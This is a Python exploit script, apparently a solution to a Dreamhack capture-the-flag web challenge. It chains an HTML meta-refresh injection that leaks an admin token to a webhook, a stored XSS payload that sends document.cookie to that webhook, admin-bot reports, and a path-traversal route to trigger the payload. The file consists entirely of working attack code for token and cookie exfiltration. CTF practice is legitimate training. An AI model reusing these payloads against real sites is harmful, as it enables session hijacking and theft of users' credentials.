import requests
import re

url = "http://host3.dreamhack.games:10517/"
bot = "http://host3.dreamhack.games:9613/"
webhook = "https://hohycgk.request.dreamhack.games"

s = requests.Session()

creds = {
    'username': 'hacked',
    'password': 'hacked'
}

# login
res = s.post(f"{url}/register", data=creds)
res = s.post(url + "/login", data=creds)

assert res.status_code == 200
print("> Logged in")

# exfil admin jwt
payload = "</pre><meta http-equiv=refresh content='0;url=%s/?e=" % webhook

res = s.post(f"{url}/recipe/upload", data={
    "name": "a",
    "ingredients": payload,
    "steps": "'>"
}, allow_redirects=False)

recipe_id = re.findall(r'/recipe\?id=([0-9]+)', res.headers['Location'])[0]
print("> Recipe ID:", recipe_id)

res = s.post(f"{bot}/report", data={
    "path": f'/recipe?id={recipe_id}'
})

assert res.json()['ok']
print("> Reported stage 1 payload")

# xss to exfil flag
token = input("Enter token: ")

payload = "<img src=x onerror=location.href=`%s/?e=${encodeURIComponent(document.cookie)}`>" % webhook

res = s.post(url + "/api/recipe/update", data={
    "id": recipe_id,
    "token": token,
    "name": payload,
    "ingredients": "a",
    "steps": "a"
})

assert res.status_code == 200
print("> Updated payload recipe")

res = s.post(f"{bot}/report", data={
    "path": f"/user?id=1/../../../recipe/{recipe_id}"
})

assert res.json()['ok']
print("> Reported stage 2 payload")